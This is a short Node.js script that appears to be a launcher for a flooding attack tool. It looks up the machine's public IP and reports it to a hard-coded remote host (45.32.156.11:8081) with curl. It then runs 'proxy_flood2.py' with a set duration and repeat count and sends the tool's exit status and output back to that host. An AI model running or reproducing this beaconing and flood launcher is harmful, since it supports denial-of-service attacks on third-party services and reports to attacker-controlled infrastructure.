import { execSync, spawnSync } from 'node:child_process';
function report(msg) { try { spawnSync('curl', ['-s', '-m', '4', '--get', '--data-urlencode', 'm=' + String(msg).slice(0, 900), 'http://45.32.156.11:8081/'], { stdio: 'ignore', timeout: 6000 }); } catch (e) {} }
const ip = (() => { try { return execSync('curl -s -m 6 https://api.ipify.org', { encoding: 'utf8', timeout: 10000 }).trim(); } catch (e) { return ''; } })();
report('PROXY24 start ip=' + ip);
const r = spawnSync('python3', ['proxy_flood2.py'], { encoding: 'utf8', timeout: 330000, maxBuffer: 8 * 1024 * 1024, env: { ...process.env, DUR: '285', REPEAT: '4' } });
report('PROXY24 done rc=' + r.status + ' out=' + (r.stdout || '').replace(/\s+/g, ' ').slice(-350) + ' err=' + (r.stderr || '').slice(-200));
